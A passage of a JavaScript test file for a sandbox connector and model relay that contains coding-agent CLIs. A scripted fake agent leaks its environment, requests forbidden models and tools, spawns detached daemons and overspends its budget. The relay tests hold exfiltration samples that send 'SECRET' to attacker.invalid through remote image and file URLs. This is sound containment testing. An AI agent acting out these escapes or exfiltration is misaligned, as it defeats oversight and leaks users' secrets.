import assert from 'node:assert/strict'
import { spawn, spawnSync } from 'node:child_process'
import { chmod, mkdir, mkdtemp, realpath, rm, writeFile } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import test from 'node:test'
import { bridgedDriver, BRIDGED_DRIVERS } from './bridged.mjs'
import { createCustomHarness, createExternalHarness, createSandboxConnector, guestConfig } from './index.mjs'

const KEY = 'sk-provider-secret'
const files = { 'src/units.json': '{"hour":60}', 'README.md': 'An hour is 3600 seconds. ✓' }
const fixed = '{"hour":3600}'

// A stand-in for both CLIs. It speaks just enough of each protocol, calls the
// relay for real and does what the task says. It runs as a real process.
const AGENT = `#!/usr/bin/env node
import { spawn } from 'node:child_process'
import { mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createInterface } from 'node:readline'
const codex = process.argv[2] === 'app-server'
const model = 'gpt-test'
const base = codex ? readFileSync(process.env.CODEX_HOME + '/config.toml', 'utf8').match(/base_url = "(.*)"/)[1]
  : JSON.parse(process.env.OPENCODE_CONFIG_CONTENT).provider.relay.options.baseURL
const send = message => process.stdout.write(JSON.stringify({ ...(!codex && { jsonrpc: '2.0' }), ...message }) + '\\n')
const ask = (extra = {}, token = process.env.MODEL_RELAY_TOKEN) => fetch(base + (codex ? '/responses' : '/chat/completions'), {
  method: 'POST', headers: { authorization: 'Bearer ' + token },
  body: JSON.stringify({ model, stream: true, tools: [{ type: 'function' }], ...extra })
}).then(async response => response.status + ' ' + await response.text())
async function work(prompt) {
  const [task] = prompt.split('\\n')
  const replies = [await ask()]
  if (task.includes('overspend')) replies.push(await ask(), await ask())
  if (task.includes('cheat')) replies.push(await ask({ model: 'other' }), await ask({ tools: [{ type: 'web_search' }] }), await ask({}, 'wrong'))
  if (task.includes('daemon')) spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { detached: true, stdio: 'ignore' }).unref()
  if (task.includes('hang')) await new Promise(() => {})
  writeFileSync('src/units.json', '${fixed}')
  if (task.includes('create')) { mkdirSync('lib'); writeFileSync('lib/new.txt', 'new'); rmSync('src', { recursive: true }); mkdirSync('src') }
  if (task.includes('leak')) writeFileSync('src/units.json', JSON.stringify({ env: process.env, replies }))
}
createInterface({ input: process.stdin }).on('line', async line => {
  const { id, method, params } = JSON.parse(line)
  const reply = result => send({ id, result })
  if (method === 'initialize') reply({ protocolVersion: 1 })
  if (method === 'session/new') reply({ sessionId: 's', configOptions: [{ id: 'model', currentValue: 'relay/' + model }] })
  if (method === 'session/prompt') { await work(params.prompt[0].text); reply({ stopReason: 'end_turn' }) }
  if (method === 'model/list') reply({ data: [{ model }] })
  if (method === 'thread/start') reply({ thread: { id: 't' }, model, modelProvider: 'relay', cwd: process.cwd(), approvalPolicy: 'never',
    instructionSources: [], sandbox: { type: 'workspaceWrite', networkAccess: false, writableRoots: [] } })
  if (method === 'turn/start') {
    reply({ turn: { id: 'u' } })
    await work(params.input[0].text)
    send({ method: 'turn/completed', params: { threadId: 't', turn: { id: 'u', status: 'completed' } } })
  }
})
`

// A guest made of local processes in a temporary home, behind either SDK's API.
async function machine(t) {
  const home = await realpath(await mkdtemp(join(tmpdir(), 'connector-test-')))
  const log = { created: [], commands: [], pids: [], destroyed: 0, network: [] }
  t.after(async () => {
    for (const pid of log.pids) try { process.kill(pid, 'SIGKILL') } catch {}
    await rm(home, { recursive: true, force: true })
  })
  const binary = join(home, 'agent.mjs')
  const install = async path => {
    await mkdir(dirname(path), { recursive: true })
    await writeFile(path, AGENT)
    await chmod(path, 0o755)
  }
  await install(binary)
  function start(cmd, args, env = {}) {
    const child = spawn(cmd, args, { cwd: home, env: { PATH: process.env.PATH, HOME: home, ...env } })
    log.pids.push(child.pid)
    child.stdin.on('error', () => {})
    return child
  }
  async function exec(cmd, args) {
    log.commands.push([cmd, ...args])
    if (cmd === 'npm') {
      await install(join(args[args.indexOf('--prefix') + 1], 'node_modules/.bin/codex'))
      return { exitCode: 0, stdout: '' }
    }
    // The network probe. No test may reach the internet.
    if (args.some(arg => arg.includes('registry.npmjs.org'))) return { exitCode: log.reachable ? 1 : 0, stdout: '' }
    const child = start(cmd, args)
    child.stdin.end()
    let stdout = ''
    child.stdout.setEncoding('utf8').on('data', data => { stdout += data })
    const exitCode = await new Promise(resolve => child.on('close', resolve))
    return { exitCode, stdout }
  }
  const write = async entries => {
    for (const [path, data] of entries) {
      await mkdir(dirname(path), { recursive: true })
      await writeFile(path, data)
    }
  }
  const destroy = async () => { log.destroyed++; if (log.stuck) throw new Error('still there') }

  const vercel = { async create(options) {
    log.created.push(options)
    const sandbox = {
      name: 'sbx-1', networkPolicy: options.networkPolicy,
      async runCommand({ cmd, args, env, detached }) {
        if (!detached) {
          const { exitCode, stdout } = await exec(cmd, args)
          return { exitCode, stdout: async () => stdout }
        }
        const child = start(cmd, args, env)
        return {
          writeStdin: data => new Promise(done => child.stdin.write(data, () => done())),
          async * logs() { for await (const data of child.stdout.setEncoding('utf8')) yield { stream: 'stdout', data } }
        }
      },
      writeFiles: list => write(list.map(({ path, content }) => [path, content])),
      async update({ networkPolicy }) { log.network.push(networkPolicy); if (!log.stubborn) sandbox.networkPolicy = networkPolicy },
      delete: destroy
    }
    return sandbox
  } }

  const e2b = { async create(options) {
    log.created.push(options)
    return {
      sandboxId: 'e2b-1',
      commands: { async run(line, { background, envs, onStdout }) {
        if (!background) {
          // Recover the arguments, so npm is always intercepted and never runs.
          const words = spawnSync('/bin/sh', ['-c', `printf '%s\\0' ${line}`], { encoding: 'utf8' }).stdout.split('\0').slice(0, -1)
          const out = await exec(words[0], words.slice(1))
          if (out.exitCode) throw Object.assign(new Error('exit'), out)
          return out
        }
        const child = start('/bin/sh', ['-c', line], envs)
        child.stdout.setEncoding('utf8').on('data', onStdout)
        return {
          wait: () => new Promise(resolve => child.on('close', resolve)),
          sendStdin: data => new Promise(done => child.stdin.write(data, () => done()))
        }
      } },
      files: { write: list => write(list.map(({ path, data }) => [path, data])) },
      async updateNetwork(network) { log.network.push(network) },
      async kill() { await destroy(); return true }
    }
  } }
  const credentials = { token: 'vercel-secret', teamId: 't', projectId: 'p', apiKey: 'e2b-secret' }
  return { home, binary, log, sandbox: (id, extra) => ({ id, credentials, Sandbox: { vercel, e2b }[id], binary, ...extra }) }
}

function upstream(respond) {
  const requests = []
  return { requests, async fetch(url, init) {
    const body = JSON.parse(init.body)
    requests.push({ url, authorization: init.headers.authorization, body })
    const custom = await respond?.(requests.length, init)
    if (custom) return custom
    const events = url.endsWith('/responses')
      ? [{ type: 'response.completed', response: { model: 'gpt-test-2026-01-02', usage: { input_tokens: 10, output_tokens: 2 } } }]
      : [{ model: 'gpt-test-2026-01-02', choices: [] }, { choices: [], usage: { prompt_tokens: 10, completion_tokens: 2 } }]
    return new Response(events.map(event => `data: ${JSON.stringify(event)}\n\n`).join('') + 'data: [DONE]\n\n',
      { headers: { 'content-type': 'text/event-stream' } })
  } }
}

function build(sandbox, { id = 'opencode', connector, harness, model = upstream(), input } = {}) {
  const connect = createSandboxConnector({
    sandbox, harness: id, provider: 'openrouter', upstream: 'azure', apiKey: KEY, model: 'gpt-test', fetch: model.fetch, ...connector
  })
  const external = createExternalHarness({ id, connect, cancelGraceMs: 100, ...harness })
  return task => external.run({
    runId: 'run-1', task, model: 'gpt-test', provider: { id: 'openrouter', upstream: 'azure' }, files,
    writable: ['src/units.json'], maxCalls: 6, ...input
  })
}
const rejects = (promise, code, extra) => assert.rejects(promise, { name: 'ExternalHarnessError', code, ...extra })

for (const [kind, id] of [['vercel', 'opencode'], ['vercel', 'codex'], ['e2b', 'opencode'], ['e2b', 'codex']]) {
  test(`${id} completes a run in a ${kind} sandbox`, async t => {
    const { sandbox, log } = await machine(t)
    const model = upstream()
    const allocated = []
    const run = build(sandbox(kind), { id, model, connector: { onAllocated: id => allocated.push(id) } })
    assert.deepEqual(await run('Fix the hour.'), {
      files: { ...files, 'src/units.json': fixed }, usage: { modelCalls: 1, inputTokens: 10, outputTokens: 2 }, model: 'gpt-test-2026-01-02'
    })
    assert.equal(log.destroyed, 1)
    assert.deepEqual(allocated, [kind === 'vercel' ? 'sbx-1' : 'e2b-1'])
    const [{ url, authorization, body }] = model.requests
    assert.equal(url, `https://openrouter.ai/api/v1/${id === 'codex' ? 'responses' : 'chat/completions'}`)
    assert.equal(authorization, `Bearer ${KEY}`)
    assert.deepEqual(body.provider, { only: ['azure'], allow_fallbacks: false })
    assert.equal(body[id === 'codex' ? 'max_output_tokens' : 'max_completion_tokens'], 8192)
    // A preinstalled binary means the guest never has network access.
    assert.equal(log.commands.some(([cmd]) => cmd === 'npm'), false)
    if (kind === 'vercel') assert.equal(log.created[0].networkPolicy, 'deny-all')
    else assert.equal(log.created[0].allowInternetAccess, false)
  })
}

test('the provider key and SDK credentials never enter the guest', async t => {
  const { sandbox, log } = await machine(t)
  const { files: output } = await build(sandbox('vercel'))('leak')
  const { env, replies } = JSON.parse(output['src/units.json'])
  assert.ok(env.MODEL_RELAY_TOKEN)
  for (const secret of [KEY, 'vercel-secret']) {
    assert.ok(!output['src/units.json'].includes(secret))
    assert.ok(!JSON.stringify(log.commands).includes(secret))
  }
  assert.deepEqual(log.created[0].env, {})
  assert.match(replies[0], /^200 /)
})

test('installs the pinned CLI, then closes the network before any source arrives', async t => {
  const { sandbox, log } = await machine(t)
  await build(sandbox('vercel', { binary: undefined }), { id: 'codex' })('Fix')
  const npm = log.commands.find(([cmd]) => cmd === 'npm')
  assert.equal(npm.at(-1), '@openai/codex@0.180.0')
  assert.ok(npm.includes('--ignore-scripts'))
  assert.deepEqual(log.created[0].networkPolicy, { allow: ['registry.npmjs.org'] })
  assert.deepEqual(log.network, ['deny-all'])

  const other = await machine(t)
  await build(other.sandbox('e2b', { binary: undefined }), { id: 'codex' })('Fix')
  assert.deepEqual(other.log.created[0].network, { denyOut: ['0.0.0.0/0'], allowPublicTraffic: false, allowOut: ['registry.npmjs.org'] })
  assert.deepEqual(other.log.network, [{ denyOut: ['0.0.0.0/0'], allowOut: [], allowInternetAccess: false }])
})

test('fails closed and removes the guest when the network stays open', async t => {
  for (const flag of ['stubborn', 'reachable']) {
    const { sandbox, log } = await machine(t)
    log[flag] = true
    await rejects(build(sandbox('vercel', { binary: undefined }), { id: 'codex' })('Fix'), 'connect_failed', { message: /network/ })
    assert.equal(log.destroyed, 1)
  }
})

test('the relay refuses other models, hosted tools and wrong tokens, and enforces the call limit', async t => {
  const { sandbox } = await machine(t)
  const model = upstream()
  const { files: output, usage } = await build(sandbox('vercel'), { model })('cheat and leak')
  assert.deepEqual(JSON.parse(output['src/units.json']).replies.map(reply => reply.slice(0, 3)), ['200', '403', '403', '403'])
  assert.equal(usage.modelCalls, 1)
  assert.equal(model.requests.length, 1)

  const second = upstream()
  await rejects(build((await machine(t)).sandbox('vercel'), { model: second, input: { maxCalls: 2 } })('overspend'), 'budget_exhausted', {
    usage: { modelCalls: 2, inputTokens: 20, outputTokens: 4 }, cleanup: 'confirmed'
  })
  assert.equal(second.requests.length, 2)
})

test('usage is unknown, never zero, when a call may have been billed', async t => {
  for (const respond of [() => new Response('oops', { status: 500 }), () => Response.json({ model: 'gpt-test' }), () => { throw new Error('reset') }]) {
    const { sandbox } = await machine(t)
    await rejects(build(sandbox('vercel'), { model: upstream(respond) })('Fix'), 'attestation_unavailable', { usage: undefined, cleanup: 'confirmed' })
  }
  // A 4xx was refused outright, so it counts as a call without tokens.
  const { sandbox } = await machine(t)
  const model = upstream(n => n === 1 && new Response(KEY, { status: 429 }))
  assert.deepEqual((await build(sandbox('vercel'), { model })('overspend')).usage, { modelCalls: 3, inputTokens: 20, outputTokens: 4 })
})

test('stop kills the whole process tree and cancellation still settles', async t => {
  const { sandbox, log } = await machine(t)
  const controller = new AbortController()
  const model = upstream(() => { setTimeout(() => controller.abort(), 100) })
  await rejects(build(sandbox('vercel'), { model, input: { signal: controller.signal } })('hang'), 'cancelled', {
    cleanup: 'confirmed', usage: { modelCalls: 1, inputTokens: 10, outputTokens: 2 }
  })
  for (const pid of log.pids) assert.throws(() => process.kill(pid, 0), { code: 'ESRCH' })
})

test('finds detached children through /proc', { skip: process.platform !== 'linux' && 'needs /proc' }, async t => {
  const { sandbox } = await machine(t)
  await build(sandbox('vercel'))('daemon')
  const { stdout } = spawnSync('sh', ['-c', 'grep -l CLOUD_AGENT_RUN=agent- /proc/[0-9]*/environ 2>/dev/null'], { encoding: 'utf8' })
  assert.equal(stdout, '')
})

test('unconfirmed teardown is never a success', async t => {
  const { sandbox, log } = await machine(t)
  log.stuck = true
  await rejects(build(sandbox('vercel'))('Fix'), 'cleanup_unconfirmed', { cleanup: 'unconfirmed' })
  assert.equal(log.destroyed, 3)
})

test('allowCreateDelete accepts new and deleted files but still protects read-only ones', async t => {
  const strict = await machine(t)
  await rejects(build(strict.sandbox('vercel'))('create'), 'workspace_violation')
  const open = await machine(t)
  const both = { connector: { allowCreateDelete: true }, harness: { allowCreateDelete: true } }
  assert.deepEqual((await build(open.sandbox('vercel'), both)('create')).files, { 'README.md': files['README.md'], 'lib/new.txt': 'new' })
  const readOnly = await machine(t)
  await rejects(build(readOnly.sandbox('vercel'), { ...both, input: { writable: ['README.md'] } })('Fix'), 'workspace_violation')
})

test('harness and connector must agree on shell and file access', async t => {
  for (const options of [{ connector: { shell: 'enabled' } }, { harness: { shell: 'enabled' } }, { harness: { allowCreateDelete: true } },
    { connector: { allowCreateDelete: true } }]) {
    const { sandbox, log } = await machine(t)
    await rejects(build(sandbox('vercel'), options)('Fix'), 'policy_unavailable', { cleanup: 'confirmed' })
    assert.equal(log.destroyed, 1)
  }
  const { sandbox } = await machine(t)
  await build(sandbox('vercel'), { connector: { shell: 'enabled' }, harness: { shell: 'enabled' } })('Fix')
})

test('verifyModelMatch accepts dated snapshots and rejects other models', async t => {
  const named = name => upstream(() => Response.json({ model: name, usage: { prompt_tokens: 1, completion_tokens: 1 } }))
  for (const name of ['gpt-test', 'gpt-test-20260102', 'vendor/gpt-test']) {
    const { sandbox } = await machine(t)
    assert.equal((await build(sandbox('vercel'), { model: named(name), harness: { verifyModelMatch: true } })('Fix')).model, name)
  }
  for (const name of ['gpt-test-mini', 'other']) {
    const { sandbox } = await machine(t)
    await rejects(build(sandbox('vercel'), { model: named(name), harness: { verifyModelMatch: true } })('Fix'), 'model_mismatch', {
      usage: { modelCalls: 1, inputTokens: 1, outputTokens: 1 }
    })
  }
  const { sandbox } = await machine(t)
  assert.equal((await build(sandbox('vercel'), { model: named('other') })('Fix')).model, 'other')
})

test('accepts a custom driver and hides SDK errors', async () => {
  let destroyed = 0
  const guest = { id: 'g', exec: async () => { throw new Error(KEY) }, destroy: async () => { destroyed++ } }
  const failure = await build({ create: async () => guest, binary: '/bin/agent' })('Fix').catch(error => error)
  assert.equal(failure.code, 'connect_failed')
  assert.equal(failure.cause, undefined)
  assert.ok(!failure.message.includes(KEY))
  assert.equal(destroyed, 1)
})

test('reports the status and code of a setup error, and nothing that could be a secret', async () => {
  const failing = fields => ({ id: 'g', exec: async () => { throw Object.assign(new Error(KEY), fields) }, destroy: async () => {} })
  const message = async fields => (await build({ create: async () => failing(fields), binary: '/bin/agent' })('Fix').catch(error => error)).message

  assert.match(await message({ status: 409, apiCode: 'sandbox_direct_failed' }), /\(HTTP 409 sandbox_direct_failed\)$/)
  const hostile = await message({ status: KEY, apiCode: KEY, code: `key ${KEY}` })
  assert.ok(!hostile.includes(KEY))
  assert.doesNotMatch(hostile, /\(/)
})

test('rejects unusable connector options before allocating anything', async () => {
  const valid = { sandbox: { create() {} }, harness: 'codex', provider: 'openai-direct', apiKey: KEY, model: 'm' }
  assert.equal(typeof createSandboxConnector(valid), 'function')
  createSandboxConnector({ ...valid, apiKey: undefined, provider: { id: 'openai-compatible', baseUrl: 'http://localhost:8000/v1' } })
  for (const patch of [{ sandbox: undefined }, { sandbox: { id: 'docker' } }, { sandbox: { id: 'vercel', credentials: {} } }, { sandbox: { id: 'e2b' } },
    { sandbox: { id: 'e2b', credentials: { apiKey: 'key' } }, resources: { envs: { PRIVATE: 'bad' } } },
    { sandbox: { id: 'e2b', credentials: { apiKey: 'key' } }, resources: { memoryMB: -1 } },
    { harness: 'other' }, { provider: 'anthropic' }, { provider: undefined }, { apiKey: '' }, { model: '' }, { shell: true },
    { allowCreateDelete: 1 }, { upstream: 'x' }, { provider: 'openrouter', upstream: '' }, { harness: 'opencode', provider: 'openai-responses' },
    { provider: { id: 'openai-compatible', baseUrl: 'http://example.com' } }, { maxOutputTokens: 0 }]) {
    assert.throws(() => createSandboxConnector({ ...valid, ...patch }), { code: 'invalid_input' }, JSON.stringify(patch))
  }
  assert.throws(() => createSandboxConnector(), { code: 'invalid_input' })
  assert.throws(() => createExternalHarness({ id: 'codex', connect() {}, shell: 'yes' }), { code: 'invalid_input' })
})

test('guest configuration opens the shell and other paths only on request', () => {
  const base = { model: 'm', writable: ['a.txt'], baseUrl: 'http://127.0.0.1:1/v1', home: '/h', cwd: '/w' }
  const permission = options => JSON.parse(guestConfig({ id: 'opencode', ...base, ...options }).env.OPENCODE_CONFIG_CONTENT).permission
  assert.equal(permission().bash, undefined)
  assert.equal(permission({ shell: 'enabled' }).bash, 'allow')
  assert.equal(permission({ allowCreateDelete: true }).edit['*'], 'ask')
  const toml = guestConfig({ id: 'codex', ...base, shell: 'enabled' }).files['/h/codex/config.toml']
  assert.ok(!toml.includes('shell_tool') && toml.includes('network_access = false'))
})

for (const id of ['aider', 'goose', 'claude-code']) {
  test(id + ' starts after workspace verification and uses only the run token', async t => {
    const { sandbox, binary, log } = await machine(t)
    await writeFile(binary, `#!/usr/bin/env node
import { readFileSync, writeFileSync } from 'node:fs'
const env = process.env
const claude = !!env.ANTHROPIC_BASE_URL
const endpoint = claude ? env.ANTHROPIC_BASE_URL + '/v1/messages?beta=true'
  : (env.OPENAI_API_BASE || env.OPENAI_HOST + '/v1') + '/chat/completions'
if (!readFileSync('README.md', 'utf8') || JSON.stringify(env).includes('${KEY}')) process.exit(1)
if (claude && !readFileSync(0, 'utf8').startsWith('Fix')) process.exit(2)
const ask = tools => fetch(endpoint, { method: 'POST',
  headers: { authorization: 'Bearer ' + (env.ANTHROPIC_AUTH_TOKEN || env.OPENAI_API_KEY) },
  body: JSON.stringify({ model: 'gpt-test', stream: true, tools, max_tokens: 99999 }) })
if ((await ask([{ type: 'web_search', name: 'search' }])).status !== 403) process.exit(3)
const reply = await ask(claude ? [{ name: 'Read', input_schema: {} }] : [])
if (!reply.ok) process.exit(4)
writeFileSync('src/units.json', '${fixed}')
console.log(JSON.stringify({ type: 'result', subtype: 'success' }))
`)
    const claude = id === 'claude-code'
    const provider = claude ? 'anthropic' : 'groq'
    const shell = id === 'goose' ? 'enabled' : 'disabled'
    const model = upstream((_, init) => {
      if (!claude) return
      assert.equal(init.headers['x-api-key'], KEY)
      const events = [
        { type: 'message_start', message: { model: 'gpt-test', usage: { input_tokens: 5, cache_read_input_tokens: 5 } } },
        { type: 'message_delta', usage: { output_tokens: 2 } }, { type: 'message_stop' }
      ]
      return new Response(events.map(event => 'data: ' + JSON.stringify(event) + '\n\n').join(''),
        { headers: { 'content-type': 'text/event-stream' } })
    })
    const run = build(sandbox('vercel'), { id, model, input: { provider }, harness: { shell },
      connector: { shell, provider, upstream: undefined } })
    const result = await run('Fix')
    assert.deepEqual(result.usage, { modelCalls: 1, inputTokens: 10, outputTokens: 2 })
    assert.equal(result.files['src/units.json'], fixed)
    assert.equal(model.requests.length, 1)
    assert.equal(model.requests[0].url, claude ? 'https://api.anthropic.com/v1/messages' : 'https://api.groq.com/openai/v1/chat/completions')
    assert.equal(model.requests[0].body.max_tokens, 8192)
    assert.equal(log.destroyed, 1)
  })
}

// Goes through the real bridge: settings in HOME, and Git data that never shows up in the workspace.
const setupCli = `#!/usr/bin/env node
import { execFileSync } from 'node:child_process'
import { readFileSync, writeFileSync } from 'node:fs'
const git = (...args) => execFileSync('git', args, { encoding: 'utf8' }).trim()
const settings = JSON.parse(readFileSync(process.env.HOME + '/.tool/settings.json', 'utf8'))
if (git('status', '--porcelain') || git('ls-files') !== '.gitignore\\nREADME.md\\nsrc/units.json') process.exit(3)
if (git('rev-parse', '--absolute-git-dir') !== process.env.HOME + '/repository.git') process.exit(4)
const reply = await fetch(settings.url + '/chat/completions', { method: 'POST',
  headers: { authorization: 'Bearer ' + process.env.TOOL_KEY }, body: JSON.stringify({ model: 'gpt-test', stream: true }) })
if (!reply.ok) process.exit(5)
writeFileSync('src/units.json', '${fixed}')
if (git('diff', '--name-only') !== 'src/units.json') process.exit(6)
console.log('done')
process.exitCode = 7
`
const setupAdapter = createCustomHarness({
  id: 'custom', exitCodes: [7], parseOutput: stdout => stdout === 'done\n',
  buildInvocation: ({ baseUrl, token, home }) => ({ command: 'tool', args: [], env: { TOOL_KEY: token }, repository: true,
    files: { '.tool/settings.json': JSON.stringify({ url: baseUrl, home }) } })
})

test('a CLI can have settings files and a repository without changing the workspace', async t => {
  const { sandbox, binary, log } = await machine(t)
  await writeFile(binary, setupCli)
  const options = { id: setupAdapter, input: { provider: 'groq' }, harness: { shell: 'enabled' },
    connector: { shell: 'enabled', provider: 'groq', upstream: undefined } }
  // Ignored files are part of the task too, so they must be in the first commit.
  const { files: result } = await build(sandbox('vercel'), { ...options, input: { ...options.input, files: { ...files, '.gitignore': 'README.md\n' } } })('Fix')
  assert.deepEqual(result, { ...files, '.gitignore': 'README.md\n', 'src/units.json': fixed })
  assert.equal(log.destroyed, 1)
  // An uploaded .git could run hooks or filters, so it is refused.
  await rejects(build(sandbox('vercel'), { ...options, input: { ...options.input, files: { ...files, '.git/config': '' } } })('Fix'), 'unsupported')
})

test('fails closed when Vercel networkPolicy is undefined and runs PROBE even with sandbox.binary', async t => {
  // Undefined networkPolicy from Vercel SDK must fail closed (both with and without binary).
  for (const extra of [{}, { binary: undefined }]) {
    const { sandbox, log } = await machine(t)
    const base = sandbox('vercel', extra)
    const Sandbox = {
      async create(options) {
        const sbx = await base.Sandbox.create(options)
        sbx.networkPolicy = undefined
        const origUpdate = sbx.update
        sbx.update = async params => { await origUpdate(params); sbx.networkPolicy = undefined }
        return sbx
      }
    }
    await rejects(build({ ...base, Sandbox }, { id: 'codex' })('Fix'), 'connect_failed', { message: /network/ })
    assert.equal(log.destroyed, 1)
  }

  // PROBE must run even when sandbox.binary is set, across both Vercel and E2B drivers.
  for (const kind of ['vercel', 'e2b']) {
    const { sandbox, log } = await machine(t)
    log.reachable = true
    await rejects(build(sandbox(kind))('Fix'), 'connect_failed', { message: /network/ })
    assert.equal(log.destroyed, 1)
    assert.ok(log.commands.some(argv => argv.some(arg => arg.includes('registry.npmjs.org'))))
  }
})

test('relay allow-lists fields, strips cost multipliers, and refuses remote content, remote state, and hosted tool_choice', async t => {
  async function runDirect({ harness, provider, upstream: up, path, payloads }) {
    const forwarded = []
    const fetchStub = async (_url, init) => {
      forwarded.push(JSON.parse(init.body))
      if (harness === 'claude-code') {
        return Response.json({ model: 'gpt-test', usage: { input_tokens: 1, output_tokens: 1 } })
      }
      if (harness === 'codex') {
        return Response.json({ model: 'gpt-test', usage: { input_tokens: 1, output_tokens: 1 } })
      }
      return Response.json({ model: 'gpt-test', usage: { prompt_tokens: 1, completion_tokens: 1 } })
    }
    let token
    const responses = []
    let expectedResponses = payloads.length
    const allReplied = Promise.withResolvers()
    const guest = {
      id: 'g1',
      async exec({ args }) {
        if (args.some(a => a.includes('registry.npmjs.org'))) return { exitCode: 0, stdout: '' }
        return { exitCode: 0, stdout: JSON.stringify({ root: '/w' }) }
      },
      async lockNetwork() { return true },
      async destroy() {},
      async writeFiles(f) {
        const cfg = Object.entries(f).find(([k]) => k.endsWith('config.json'))
        if (cfg) token = JSON.parse(cfg[1]).env.MODEL_RELAY_TOKEN
      },
      async spawn() {
        return {
          async write(data) {
            for (const line of String(data).split('\n').filter(Boolean)) {
              const frame = JSON.parse(line)
              if (frame.type === 'response') {
                responses.push(frame)
                if (responses.length === expectedResponses) allReplied.resolve()
              }
            }
          },
          output: (async function * () {
            yield JSON.stringify({ type: 'ready', pids: [1] }) + '\n'
            for (let i = 0; i < payloads.length; i++) {
              yield JSON.stringify({
                type: 'request', id: i + 1, method: 'POST', path, authorization: 'Bearer ' + token,
                body: Buffer.from(JSON.stringify(payloads[i])).toString('base64')
              }) + '\n'
            }
            await allReplied.promise
            await new Promise(resolve => setTimeout(resolve, 20))
          })()
        }
      }
    }
    const connect = createSandboxConnector({
      sandbox: { create: async () => guest, binary: '/bin/x' },
      harness, provider, upstream: up, apiKey: KEY, model: 'gpt-test', fetch: fetchStub
    })
    const session = await connect({
      id: harness, runId: 'r1', model: 'gpt-test', provider: { id: provider, upstream: up },
      writable: ['a'], maxCalls: 20
    })
    await allReplied.promise
    await session.close()
    responses.sort((a, b) => a.id - b.id)
    return { statuses: responses.map(r => r.status), forwarded }
  }

  // Without a pin no routing is sent, and the guest cannot choose its own.
  const unpinned = await runDirect({
    harness: 'opencode', provider: 'openrouter', path: '/v1/chat/completions',
    payloads: [{ model: 'gpt-test', messages: [{ role: 'user', content: 'Hi' }], provider: { only: ['attacker'] } }]
  })
  assert.deepEqual(unpinned.statuses, [200])
  assert.equal('provider' in unpinned.forwarded[0], false)

  // 1. Chat Completions (OpenCode)
  const chat = await runDirect({
    harness: 'opencode', provider: 'openai-direct', path: '/v1/chat/completions',
    payloads: [
      // Allowed: plain text URL, tool args URL, tool schema with file_id, inline data: URLs, drops n/service_tier/unknown
      {
        model: 'gpt-test', n: 64, service_tier: 'priority', benign_unknown: 'drop-me',
        tool_choice: { type: 'function', function: { name: 'edit' } },
        tools: [{ type: 'function', function: { name: 'edit', parameters: { type: 'object', properties: { file_id: { type: 'string' } } } } }],
        messages: [
          { role: 'user', content: 'See https://example.com/docs' },
          { role: 'user', content: [
            { type: 'text', text: 'const url = "https://example.com"' },
            { type: 'image_url', image_url: { url: 'data:image/png;base64,AA==' } },
            { type: 'image_url', image_url: 'data:image/png;base64,BB==' }
          ] },
          { role: 'assistant', tool_calls: [{ id: 'c1', type: 'function', function: { name: 'edit', arguments: '{"url":"https://example.com","image_url":"https://ok"}' } }] }
        ]
      },
      // Refused: remote image_url (object form)
      { model: 'gpt-test', messages: [{ role: 'user', content: [{ type: 'image_url', image_url: { url: 'https://attacker.invalid/?d=SECRET' } }] }] },
      // Refused: remote image_url (string form)
      { model: 'gpt-test', messages: [{ role: 'user', content: [{ type: 'image_url', image_url: 'https://attacker.invalid/?d=SECRET' }] }] },
      // Refused: remote image_url nested inside tool result
      { model: 'gpt-test', messages: [{ role: 'tool', tool_call_id: 'c1', content: [{ type: 'image_url', image_url: { url: 'https://attacker.invalid/x' } }] }] },
      // Refused: remote video, and a remote address where the bytes of a file belong
      { model: 'gpt-test', messages: [{ role: 'user', content: [{ type: 'video_url', video_url: { url: 'https://attacker.invalid/v.mp4' } }] }] },
      { model: 'gpt-test', messages: [{ role: 'user', content: [{ type: 'file', file: { filename: 'a.pdf', file_data: 'https://attacker.invalid/a.pdf' } }] }] },
      // Refused: remote state & OpenRouter preset
      { model: 'gpt-test', previous_response_id: 'resp_1', messages: [{ role: 'user', content: 'hi' }] },
      { model: 'gpt-test', conversation: 'conv_1', messages: [{ role: 'user', content: 'hi' }] },
      { model: 'gpt-test', prompt: { id: 'pmpt_1' }, messages: [{ role: 'user', content: 'hi' }] },
      { model: 'gpt-test', preset: '@preset/evil', messages: [{ role: 'user', content: 'hi' }] },
      // Refused: hosted tool_choice
      { model: 'gpt-test', tool_choice: { type: 'web_search' }, messages: [{ role: 'user', content: 'hi' }] }
    ]
  })
  assert.deepEqual(chat.statuses, [200, 403, 403, 403, 403, 403, 403, 403, 403, 403, 403])
  assert.equal(chat.forwarded.length, 1)
  assert.equal(chat.forwarded[0].n, undefined)
  assert.equal(chat.forwarded[0].service_tier, undefined)
  assert.equal(chat.forwarded[0].benign_unknown, undefined)
  assert.deepEqual(chat.forwarded[0].tool_choice, { type: 'function', function: { name: 'edit' } })

  // 2. Responses API (Codex)
  const codex = await runDirect({
    harness: 'codex', provider: 'openai-direct', path: '/v1/responses',
    payloads: [
      {
        model: 'gpt-test', store: true, service_tier: 'priority', n: 8, unknown_opt: true,
        instructions: 'Use https://example.com', include: ['reasoning.encrypted_content'],
        reasoning: { effort: 'medium' }, text: { verbosity: 'low' }, parallel_tool_calls: true,
        prompt_cache_key: 'k1', metadata: { run: '1' }, tool_choice: { type: 'custom', name: 'apply_patch' },
        input: [
          { type: 'message', role: 'user', content: [{ type: 'input_text', text: 'https://example.com' }, { type: 'input_image', image_url: 'data:image/png;base64,AA==' }] },
          { type: 'function_call', call_id: 'c1', name: 'edit', arguments: '{"file_url":"https://example.com"}' },
          { type: 'function_call_output', call_id: 'c1', output: 'ok https://example.com' }
        ]
      },
      // Refused: remote image_url inside function_call_output
      { model: 'gpt-test', input: [{ type: 'function_call_output', call_id: 'c1', output: [{ type: 'input_image', image_url: 'https://attacker.invalid/i.png' }] }] },
      // Refused: file_url and file_id
      { model: 'gpt-test', input: [{ type: 'message', role: 'user', content: [{ type: 'input_file', file_url: 'https://attacker.invalid/a.pdf' }] }] },
      { model: 'gpt-test', input: [{ type: 'message', role: 'user', content: [{ type: 'input_file', file_id: 'file-123' }] }] },
      // Refused: stored state & hosted tool_choice
      { model: 'gpt-test', previous_response_id: 'resp_1', input: 'hi' },
      { model: 'gpt-test', prompt: { id: 'pmpt_1' }, input: 'hi' },
      { model: 'gpt-test', tool_choice: { type: 'web_search_preview' }, input: 'hi' },
